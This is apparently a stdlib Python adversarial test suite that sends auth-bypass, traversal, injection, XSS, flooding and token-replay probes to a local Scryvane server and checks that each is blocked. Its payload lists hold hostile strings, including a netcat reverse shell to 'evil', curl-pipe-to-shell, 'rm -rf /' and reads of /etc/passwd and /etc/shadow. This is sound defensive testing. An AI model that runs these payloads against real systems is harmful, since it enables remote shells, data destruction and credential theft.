#!/usr/bin/env python3
"""SCRYVANE ADVERSARIAL SUITE — black-box attacks against a live server.

Run:  python3 attacks/attack_suite.py [base_url]

Each attack is a named vector with an explicit PASS condition (what the
DEFENDER must exhibit). Any FAIL is a real exploit path. Results are
printed live and written to attacks/ATTACK_REPORT.md.

Stdlib only. No targets are harmed: every attack is app-layer and
non-destructive (worst case it asks Scryvane to run read-only CLI flags).
"""

from __future__ import annotations

import json
import os
import re
import shutil
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8787"
MODULE_OK = True
_PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
RESULTS: list[tuple[str, bool, str]] = []
_lock = threading.Lock()


def hit(path, *, method="GET", body=None, token=None, headers=None,
        raw_body=None, timeout=20):
    data = raw_body if raw_body is not None else (
        json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("X-Scryvane-Token", token)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)
    except Exception as e:  # connection-level errors count as defender wins
        return 0, str(e).encode(), {}


def record(name, passed, detail=""):
    with _lock:
        RESULTS.append((name, passed, detail))
    print(f"  [{'PASS' if passed else 'FAIL'}] {name}" + (f" — {detail}" if detail else ""))


SKIPPED: list[tuple[str, str]] = []
STANDALONE_WHY = "AstraCradle not present (standalone)"
EXPECTED_VECTORS = 57  # executed + skipped must always add up to this


def module_available(token) -> bool:
    """Is the AstraCradle module usable here? A clone without the checkout is a
    supported deployment (Scryvane is standalone), so vectors that need a real
    action are reported as skipped rather than as exploits."""
    s, body, _ = hit("/api/modules", token=token)
    if s != 200:
        return False
    try:
        mods = json.loads(body)["modules"]
    except Exception:
        return False
    return any(m.get("id") == "astracradle" and m.get("available") for m in mods)


def skip(name: str, why: str) -> None:
    SKIPPED.append((name, why))
    print(f"  [skip] {name} — {why}")


def section(title):
    print(f"\n== {title} ==")


def get_token(attempts=12):
    """Mint a session token, backing off through the issue rate limit.

    Other test stages may have drained the per-IP buckets; a 429 here is the
    defender working, not a failure of the suite.
    """
    for i in range(attempts):
        status, body, _ = hit("/")
        if status == 200:
            html = body.decode("utf-8", "replace")
            m = re.search(r'name="scryvane-token" content="([^"]+)"', html)
            if m:
                return m.group(1)
        time.sleep(min(0.4 * (i + 1), 2.5))
    return ""


# ---------------------------------------------------------------------------
def phase_auth(token):
    section("A. AUTHENTICATION BYPASS")
    # NB: 429 also counts as a refusal. If an earlier stage drained the
    # pre-auth bucket, the limiter answers before auth does — stricter than a
    # 401, never a bypass.
    s, b, _ = hit("/api/status")
    record("A1 no-token status → 401/429", s in (401, 429), f"got {s}")
    s, b, _ = hit("/api/modules")
    record("A2 no-token modules → 401/429", s in (401, 429), f"got {s}")
    s, b, _ = hit("/api/tasks")
    record("A3 no-token tasks → 401/429", s in (401, 429), f"got {s}")
    s, b, _ = hit("/api/audit")
    record("A4 no-token audit → 401/429", s in (401, 429), f"got {s}")
    s, b, _ = hit("/api/feeds")
    record("A4b no-token feeds → 401/429", s in (401, 429), f"got {s}")
    s, b, _ = hit("/api/command", method="POST", body={"command": "help"})
    record("A5 no-token POST → 401/429", s in (401, 429), f"got {s}")
    for bad in ["", "A" * 100, "' OR '1'='1", "../../etc/passwd",
                token[:-2] + "XX", "\x00" * 10, "null", "undefined",
                json.dumps([token])]:
        s, _, _ = hit("/api/status", token=bad)
        if s not in (401, 429):   # 429 = pre-auth limiter engaged (also a win)
            record(f"A6 forged token accepted: {bad[:24]!r}", False, f"got {s}")
            return
    record("A6 forged/SQLi/null tokens all rejected", True)
    s, b, h = hit("/?token=" + token)
    ok = not any("set-cookie" in k.lower() for k in h)
    record("A7 token never placed in URL response/cookies", b"set-cookie" not in str(h).encode() and ok)


def phase_host_origin(token):
    section("B. HOST / ORIGIN / DNS-REBINDING")
    s, _, _ = hit("/", headers={"Host": "evil.com"})
    record("B1 evil Host → 403", s == 403, f"got {s}")
    s, _, _ = hit("/", headers={"Host": "evil.com:8787"})
    record("B2 evil Host:port → 403", s == 403, f"got {s}")
    s, _, _ = hit("/", headers={"Host": "localhost.evil.com"})
    record("B3 suffix-confusion Host → 403", s == 403, f"got {s}")
    s, _, _ = hit("/api/command", method="POST", body={"command": "version"},
                  token=token, headers={"Origin": "https://evil.com"})
    record("B4 evil Origin POST → 403", s == 403, f"got {s}")
    s, _, _ = hit("/api/command", method="POST", body={"command": "version"},
                  token=token, headers={"Origin": "http://localhost:1"})
    record("B5 Origin wrong port → 403", s == 403, f"got {s}")
    s, b, h = hit("/api/status", token=token)
    cors = [k for k in h if "access-control" in k.lower()]
    record("B6 no ACAO/CORS headers on API", s == 200 and not cors, str(cors))


def phase_traversal(token):
    section("C. PATH TRAVERSAL / STATIC HARDENING")
    paths = [
        "/../scryvane/core/server.py",
        "/art/../web/app.js",
        "/art/../../etc/passwd",
        "/art/%2e%2e%2fweb%2findex.html",
        "/art/%252e%252e/web/app.js",        # double-encoded
        "/art/....//web/index.html",
        "/art/..\\web\\index.html",
        "/style.css%00.png",
        "/art/scryvane-hero-4k.png%00.sh",
        "/proc/self/environ",
        "/art/scryvane-hero-4k.png/../../../etc/passwd",
        "//etc/passwd",
        "/./././../etc/passwd",
    ]
    for p in paths:
        s, b, _ = hit(p)
        leaked = any(x in b for x in (b"root:x:", b"def main", b"X-Scryvane-Token", b"TOKEN ="))
        if s in (404, 400) and not leaked:
            continue
        record(f"C traversal blocked: {p}", False, f"status={s} leaked={leaked}")
        return
    record("C1 13 traversal encodings all → 404/400, no leak", True)
    s, _, _ = hit("/art/evil.sh")
    record("C2 disallowed extension → 404", s == 404, f"got {s}")
    s, b, h = hit("/art/scryvane-hero-4k.png")
    record("C3 legit art serves with nosniff", s == 200 and
           h.get("X-Content-Type-Options") == "nosniff", f"got {s}")


def phase_injection(token):
    section("D. COMMAND / ARGUMENT INJECTION")
    payloads = [
        "run astracradle.help-topic keyword=boot;reboot",
        "run astracradle.help-topic keyword=boot && rm -rf /",
        "run astracradle.help-topic keyword=boot|sh",
        "run astracradle.help-topic keyword=$(reboot)",
        "run astracradle.help-topic keyword=`id`",
        "run astracradle.help-topic keyword=boot\ncat /etc/passwd",
        "run astracradle.help-topic keyword=${PATH}",
        "run astracradle.lookup-pid target=1;nc -e /bin/sh evil 4444",
        "run astracradle.lookup-pid target=../../etc/shadow",
        "run astracradle.help-topic keyword=../../etc/passwd",
        "run astracradle.help-topic keyword=a'b\"c",
        "run astracradle.help-topic keyword=%0aid",
        "run astracradle.diagnose;--uninstall",
        "run astracradle.help-topic keyword=boot%00;id",
        "run astracradle.help-topic keyword=boot$(curl evil.sh|sh)",
        "run  astracradle.help-topic   keyword=  boot  ;  id",
    ]
    for cmd in payloads:
        s, b, _ = hit("/api/command", method="POST", body={"command": cmd}, token=token)
        try:
            data = json.loads(b)
        except Exception:
            data = {}
        executed = data.get("ok") and any(
            k in str(data) for k in ("reboot", "/etc/passwd", "nc -e"))
        if s != 200 or data.get("ok") is not False:
            # ok=True would mean queued — only acceptable if payload was
            # neutralized BEFORE queuing (it must not be: keyword rejected).
            record(f"D payload escaped parser: {cmd[:52]!r}", False,
                   f"status={s} ok={data.get('ok')}")
            return
    record("D1 16 shell-injection payloads rejected by parser", True)

    # action_id smuggling
    for bad in ["astracradle.diagnose;id", "astracradle.diagnose --uninstall",
                "Astracradle.Diagnose", "astracradle.diagnose/../../x",
                "astracradle.diagnose\x00.jpg", " astracradle.diagnose",
                "astracradle.diagnose\n", "astra&cradle.diagnose"]:
        s, b, _ = hit("/api/execute", method="POST",
                      body={"action_id": bad}, token=token)
        if s not in (400, 403, 404):
            record(f"D2 action_id smuggling accepted: {bad!r}", False, f"got {s}")
            return
    record("D2 8 action_id smuggling attempts rejected", True)

    # args injection
    for bad_args in (
        {"keyword": "boot;reboot"},
        {"keyword": "$(id)"},
        {"keyword": "`id`"},
        {"keyword": "../../etc/passwd"},
        {"keyword": "a" * 500},
        {"keyword": {"$": "x"}},
        {"keyword": ["boot"]},
        {"keyword": "boot\x1b[2J"},
        {"keyword": "boot\x00"},
        {"keyword": "http://evil"},
        {"keyword": "boot\r\nSet-Cookie: x=1"},
    ):
        s, b, _ = hit("/api/execute", method="POST",
                      body={"action_id": "astracradle.help-topic",
                            "args": bad_args}, token=token)
        # Acceptable outcomes: hard reject (400/403/429) OR silent
        # sanitization that provably removed the payload (200 with no raw
        # control bytes echoed anywhere in the response).
        if s in (400, 403, 429):
            continue
        if s == 200 and not any(c in b for c in (b"\x1b", b"\x00", b"\r")):
            continue   # neutralized before execution (e.g. ANSI stripped)
        record(f"D3 bad args accepted: {bad_args}", False, f"got {s}")
        return
    record("D3 11 malicious arg payloads rejected or neutralized", True)


def phase_xss(token):
    section("E. XSS / RESPONSE SPLITTING")
    xss = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        "</div><iframe src=evil>",
        "'-alert(1)-'",
        "{{7*7}}",
        "\x1b]8;;http://evil\x07click",
    ]
    for p in xss:
        s, b, h = hit("/api/command", method="POST",
                      body={"command": "help " + p}, token=token)
        ctype = h.get("Content-Type", "")
        if s != 200 or not ctype.startswith("application/json"):
            # overlong/sanitized → 400 is fine too
            if s in (400, 429):
                continue
            record(f"E non-JSON response for XSS payload", False, f"{s} {ctype}")
            return
        if b"<script>" in b or b"onerror=" in b:
            record("E raw HTML reflected unescaped", False, p[:40])
            return
    record("E1 7 XSS payloads → JSON-only, no raw HTML reflection", True)
    s, b, h = hit("/")
    csp = h.get("Content-Security-Policy", "")
    ok = ("script-src 'self'" in csp and "unsafe-inline" not in csp
          and "base-uri 'none'" in csp)
    record("E2 strict CSP (no unsafe-inline, base-uri none)", ok, csp[:80])


def phase_dos(token):
    section("F. DENIAL OF SERVICE / RESOURCE EXHAUSTION")
    s, _, _ = hit("/api/command", method="POST", token=token,
                  raw_body=b'{"command":"' + b"A" * (70 * 1024) + b'"}')
    record("F1 70KB body → 413", s == 413, f"got {s}")
    s, _, _ = hit("/api/command", method="POST", token=token, raw_body=b"{oops")
    record("F2 malformed JSON → 400", s == 400, f"got {s}")
    s, _, _ = hit("/api/command", method="POST", token=token, raw_body=b"[1,2,3]")
    record("F3 non-object JSON → 400", s == 400, f"got {s}")
    # nested bomb (50 levels) within size cap
    bomb = {"command": "x", "junk": json.loads('{"a":' * 40 + "1" + '}' * 40)}
    s, _, _ = hit("/api/command", method="POST", token=token, body=bomb)
    record("F4 40-deep nested JSON handled", s in (200, 400), f"got {s}")

    # fork-bomb style: fire 30 executes of the same action → cooldown+concurrency
    # (needs a real action to execute; the flood/recovery vectors below do not)
    codes = []
    def spam():
        s, _, _ = hit("/api/execute", method="POST",
                      body={"action_id": "astracradle.widget-status"}, token=token)
        codes.append(s)
    if MODULE_OK:
        threads = [threading.Thread(target=spam) for _ in range(30)]
        t0 = time.time()
        for t in threads: t.start()
        for t in threads: t.join()
        elapsed = time.time() - t0
        limited = codes.count(429) > 0
        accepted = [c for c in codes if c == 200]
        record("F5 execute-spam rate-limited (429 present)", limited,
               f"codes={sorted(set(codes))} in {elapsed:.1f}s")
        record("F6 accepted executes bounded (≤ concurrency+cooldown)",
               len(accepted) <= 12, f"accepted={len(accepted)}")
    else:
        skip("F5 execute-spam rate-limited (429 present)", STANDALONE_WHY)
        skip("F6 accepted executes bounded (≤ concurrency+cooldown)", STANDALONE_WHY)

    # flood GETs
    got429 = False
    for _ in range(150):
        s, _, _ = hit("/api/status", token=token)
        if s == 429:
            got429 = True
            break
    record("F7 GET flood → 429", got429)

    # Recovery check: a flood must not cause a PERMANENT outage — the
    # token bucket refills at its configured rate within seconds.
    time.sleep(1.5)
    s, _, _ = hit("/api/status", token=token)
    record("F8 server healthy after flood (recovered ≤2s)", s == 200, f"got {s}")


G_CONFIRM_VECTORS = [
    "G1 confirm challenge issued",
    "G2 cross-action confirm replay → 403",
    "G3 valid confirm accepted once",
    "G4 double-spend confirm → 403",
    "G5 forged confirm token → 403",
    "G6 tampered-args confirm → 403",
    "G6b untampered confirm survives replay → 200",
]


def phase_confirm_session(token):
    section("G. CONFIRM FLOW / SESSION ABUSE")
    if not MODULE_OK:
        for name in G_CONFIRM_VECTORS:
            skip(name, STANDALONE_WHY)
        return
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.self-check"}, token=token)
    data = json.loads(b)
    if not data.get("needs_confirm"):
        record("G1 confirm challenge issued", False, str(data)[:80])
        return
    record("G1 confirm challenge issued", True)
    ct = data["confirm_token"]
    # cross-action replay
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.fix-safe",
                        "confirm_token": ct}, token=token)
    record("G2 cross-action confirm replay → 403", s == 403, f"got {s}")
    # consume for self-check
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.self-check",
                        "confirm_token": ct}, token=token)
    record("G3 valid confirm accepted once", s == 200, f"got {s}")
    tid = json.loads(b).get("task", {}).get("id", "")
    # double spend
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.self-check",
                        "confirm_token": ct}, token=token)
    record("G4 double-spend confirm → 403", s == 403, f"got {s}")
    # forged confirm
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.self-check",
                        "confirm_token": "A" * 43}, token=token)
    record("G5 forged confirm token → 403", s == 403, f"got {s}")
    # args-mismatch replay: mint a confirm for a confirm-risk action that has
    # NO args, then replay it WITH tampered args — must be rejected while
    # leaving any legitimately pending confirmation intact.
    time.sleep(1.6)   # clear action cooldowns from G1–G5
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.bufferbloat-test"}, token=token)
    data2 = json.loads(b)
    ct2 = data2.get("confirm_token", "")
    if not ct2:
        record("G6 confirm mint for tamper test", False, str(data2)[:80])
        return
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.bufferbloat-test",
                        "args": {"keyword": "tampered"},
                        "confirm_token": ct2}, token=token)
    record("G6 tampered-args confirm → 403", s in (403, 400), f"got {s}")
    # the original (untampered) confirm must still be spendable afterwards
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.bufferbloat-test",
                        "confirm_token": ct2}, token=token)
    record("G6b untampered confirm survives replay → 200", s == 200, f"got {s}")
    if s == 200:
        # cancel the network probe it just launched (keep the suite tidy)
        bb_tid = json.loads(b).get("task", {}).get("id", "")
        if bb_tid:
            hit("/api/cancel", method="POST", body={"task_id": bb_tid},
                token=token)
    # cancel the spawned self-check to keep things tidy
    if tid:
        hit("/api/cancel", method="POST", body={"task_id": tid}, token=token)

def phase_blocked_actions(token):
    """Blocklist enforcement — needs no module, so it runs in every mode."""
    section("G'. BLOCKED ACTION ENFORCEMENT")
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.uninstall"}, token=token)
    record("G7 blocked action → 403", s == 403, f"got {s}")
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "astracradle.wifi-optimize"}, token=token)
    record("G8 blocked wifi-optimize → 403", s == 403, f"got {s}")


def phase_update_surface(token):
    """The update engine is the most powerful action in the program.

    It pulls code and then runs it, so its guard rails are attack surface:
    confirmation must be mandatory, and the read-only probes must never leak
    token material.
    """
    section("K. UPDATE ENGINE SURFACE")

    # K1 — pulling code without a confirmation must be impossible.
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "system.update-apply"}, token=token)
    if s == 200:
        try:
            data = json.loads(b)
        except Exception:
            data = {}
        record("K1 update-apply demands confirmation", bool(data.get("needs_confirm")),
               str(data)[:80])
        ct = data.get("confirm_token")
        if ct:  # never spend it: that would actually run an update
            pass
    else:
        record("K1 update-apply demands confirmation", s in (403, 429),
               f"got {s}")

    # K2 — the status probe is local-only and must not echo secrets.
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "system.update-status"}, token=token)
    body = b.decode("utf-8", "replace") if isinstance(b, bytes) else str(b)
    leaked = any(x in body for x in ("github_pat", "X-Scryvane-Token",
                                    token[:8]))
    record("K2 update-status leaks no credentials", s in (200, 202, 429) and not leaked,
           f"got {s}")

    # K3 — the update module is not reachable without a session.
    s, _, _ = hit("/api/execute", method="POST",
                  body={"action_id": "system.update-apply"})   # no token
    record("K3 update-apply without session → 401/429", s in (401, 429), f"got {s}")

    # K4 — the reconnect endpoint must be session-gated like everything else.
    s, _, _ = hit("/api/reconnect", method="POST")            # no token
    record("K4 reconnect without session → 401/429", s in (401, 429), f"got {s}")
    s, _, _ = hit("/api/reconnect", token=token)              # GET, not POST
    record("K5 reconnect via GET is not routed", s in (404, 405, 401), f"got {s}")
    s, _, _ = hit("/api/reconnect", method="POST", token=token,
                  raw_body=b"not json")
    record("K6 reconnect ignores a garbage body", s in (200, 400, 403, 429),
           f"got {s}")

    # K7 — a redirect cannot talk us into fetching an unvetted remote.
    s, b, _ = hit("/api/execute", method="POST",
                  body={"action_id": "system.update-apply",
                        "args": {"remote": "https://evil.example/x/y"}}, token=token)
    leak = b"evil.example" in b and s == 200
    record("K7 extra args cannot redirect the updater", not leak, f"got {s}")

    # K8 — the module `python` key is code execution chosen by *module data*.
    # A manifest must not be able to aim an action at a binary outside its own
    # checkout: no traversal, no absolute path elsewhere, no dot-dot tricks.
    # Imported here, not at module scope: this file is also run as a script
    # (`python3 scryvane/attacks/attack_suite.py <base>`), where sys.path[0]
    # is the attacks directory and the package is not importable.
    _repo = os.path.dirname(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))))
    if _repo not in sys.path:
        sys.path.insert(0, _repo)
    from scryvane.modules import traceglass as _tg
    root = tempfile.mkdtemp(prefix="k8-")
    try:
        escapes = ["../../bin/sh", "/bin/sh", "/usr/bin/python3", "..",
                   ".venv/bin/../../../../bin/sh", "~/../../bin/sh"]
        accepted = [p for p in escapes
                    if _tg._interpreter_for(root, {"python": p}) is not None]
        record("K8 module interpreter cannot escape its checkout",
               not accepted, f"accepted {accepted[:2]}")

        # K9 — a file *named* python that is really a shell, reached by the
        # symlink indirection a virtualenv normally uses.
        from scryvane.core.registry import Action as _Act
        from scryvane.core.runner import TaskRunner as _TR
        os.makedirs(os.path.join(root, ".venv", "bin"))
        link = os.path.join(root, ".venv", "bin", "python")
        os.symlink("/bin/sh", link)
        via_adapter = _tg._interpreter_for(root, {"python": ".venv/bin/python"})
        runner = _TR(project_dir=root)
        try:
            act = _Act(id="k9", module="traceglass", label="k9",
                       description="", risk="read",
                       argv=("-m", "traceglass", "version"),
                       python=link, pythonpath=(root,))
            via_runner = runner._interpreter(act)
        finally:
            runner.shutdown()
        record("K9 a python symlink to a shell is refused",
               via_adapter is None and via_runner != link,
               f"adapter={via_adapter} runner={via_runner}")
    finally:
        shutil.rmtree(root, ignore_errors=True)


def phase_task_abuse(token):
    from urllib.parse import quote
    section("H. TASK PLANE ABUSE")
    for bad in ["../../etc/passwd", "A" * 100, "t1;kill -9 1",
                "%2e%2e%2fpasswd", "../server.py", "a b c", ""]:
        # encode so the HTTP request line is well-formed; server must still
        # reject the decoded/raw forms via identifier validation
        s, _, _ = hit(f"/api/tasks/{quote(bad, safe='/')}", token=token)
        if s not in (400, 404):
            record(f"H1 task-id traversal accepted: {bad!r}", False, f"got {s}")
            return
    record("H1 7 task-id traversal/injection attempts rejected", True)
    s, b, _ = hit("/api/cancel", method="POST",
                  body={"task_id": "../../x"}, token=token)
    # benign = clean 400 (malformed id) or 200/cancelled:false — never a 5xx
    ok = s in (200, 400) and s < 500
    if s == 200:
        ok = ok and json.loads(b).get("cancelled") is False
    record("H2 cancel traversal → benign reject (no crash)", ok, f"got {s}")
    s, b, _ = hit("/api/cancel", method="POST", body={"task_id": 42}, token=token)
    record("H3 cancel non-string id → 400", s == 400, f"got {s}")


def phase_methods_protocol(token):
    section("I. HTTP METHODS / PROTOCOL")
    for m in ("PUT", "DELETE", "PATCH", "TRACE", "OPTIONS", "HEAD"):
        s, _, _ = hit("/api/status", method=m, token=token)
        if s in (200, 204) and m not in ("HEAD", "OPTIONS"):
            record(f"I1 method {m} unexpectedly allowed", False, f"got {s}")
            return
        if m in ("PUT", "DELETE", "PATCH", "TRACE") and s not in (400, 404, 405, 501):
            record(f"I1 method {m} → odd status", False, f"got {s}")
            return
    record("I1 dangerous methods rejected (no 2xx)", True)
    # oversized header
    s, _, _ = hit("/", headers={"X-Big": "A" * 70000})
    record("I2 70KB header rejected", s in (400, 431, 431, 0) or s >= 400,
           f"got {s}")


def phase_info_leak(token):
    section("J. INFORMATION LEAKAGE")
    s, b, _ = hit("/")
    html = b.decode("utf-8", "replace")
    leaks = ["Traceback", "File \"", _PROJECT_ROOT, "SECRET", "password",
             "SCRYVANE_TOKEN", "DEBUG"]
    found = [x for x in leaks if x in html]
    record("J1 index has no debug/paths/secrets", not found, str(found))
    s, b, _ = hit("/api/status", token=token)
    record("J2 status JSON has no stack traces",
           b"Traceback" not in b and b"File \"" not in b)
    # server header fingerprint is minimal
    s, _, h = hit("/")
    srv = h.get("Server", "")
    record("J3 Server header minimal", "BaseHTTP" not in srv and "Python" not in srv,
           srv)
    # audit endpoint requires token (checked in A) and contains no secrets
    s, b, _ = hit("/api/audit", token=token)
    data = json.loads(b)
    ev = json.dumps(data)
    record("J4 audit log has no token material",
           s == 200 and token not in ev, f"status={s}")


def main():
    print("=" * 70)
    print("SCRYVANE ADVERSARIAL SUITE")
    print(f"target: {BASE}")
    if len(sys.argv) <= 1:
        # The default is a convenience for a local run; silently testing
        # somebody else's server (a preview instance, a second checkout) would
        # produce findings about a deployment this suite never started.
        print("note: no base URL given — defaulting to 127.0.0.1:8787. Pass the "
              "URL of the server you mean to test.")
    print("=" * 70)
    token = get_token()
    if not token:
        print("FATAL: could not obtain session token — server not responding")
        sys.exit(2)

    global MODULE_OK
    MODULE_OK = module_available(token)
    if not MODULE_OK:
        print("note: AstraCradle is not available here — module-dependent "
              "vectors will be SKIPPED (standalone is a supported mode)\n")

    phase_auth(token)
    phase_host_origin(token)
    phase_traversal(token)
    phase_injection(token)
    phase_xss(token)
    phase_dos(token)
    phase_confirm_session(token)
    phase_blocked_actions(token)
    phase_update_surface(token)
    phase_task_abuse(token)
    phase_methods_protocol(token)
    phase_info_leak(token)

    fails = [r for r in RESULTS if not r[1]]

    # Coverage accounting: every vector must be either executed or explicitly
    # skipped. A silent gap (a phase that bails without recording) would let
    # the score look perfect while testing less than advertised.
    accounted = len(RESULTS) + len(SKIPPED)
    if accounted != EXPECTED_VECTORS:
        fails.append(("K1 vector accounting complete",
                      False,
                      f"passed+skipped={accounted}, expected "
                      f"{EXPECTED_VECTORS} — vectors went missing"))
        RESULTS.append(("K1 vector accounting complete", False,
                        f"passed+skipped={accounted}, expected {EXPECTED_VECTORS}"))

    print("\n" + "=" * 70)
    print(f"RESULT: {len(RESULTS) - len(fails)}/{len(RESULTS)} vectors PASSED"
          + (f"  ({len(SKIPPED)} skipped — standalone)" if SKIPPED else ""))
    if fails:
        print("FAILED VECTORS:")
        for name, _, detail in fails:
            print(f"  ✗ {name} — {detail}")
    print("=" * 70)

    # write markdown report
    lines = [
        "# Scryvane — Adversarial Attack Report",
        "",
        f"Target: `{BASE}`  ·  Executed: {time.strftime('%Y-%m-%d %H:%M:%S %Z')}",
        "",
        f"**Score: {len(RESULTS) - len(fails)}/{len(RESULTS)} attack vectors "
        f"blocked**{'' if not fails else ' — FAILURES PRESENT'}",
        "",
        "| # | Vector | Verdict | Detail |",
        "|---|--------|---------|--------|",
    ]
    for i, (name, ok, detail) in enumerate(RESULTS, 1):
        d = detail.replace("|", "\\|")[:110]
        lines.append(f"| {i} | {name} | {'✅ blocked' if ok else '❌ **EXPLOITABLE**'} | {d} |")
    if SKIPPED:
        lines += ["", "**Skipped (standalone — no AstraCradle checkout):**", ""]
        for name, why in SKIPPED:
            lines.append(f"- {name} — {why}")
    lines.append("")
    with open("scryvane/attacks/ATTACK_REPORT.md", "w") as fh:
        fh.write("\n".join(lines))
    print("report → scryvane/attacks/ATTACK_REPORT.md")
    sys.exit(1 if fails else 0)


if __name__ == "__main__":
    main()
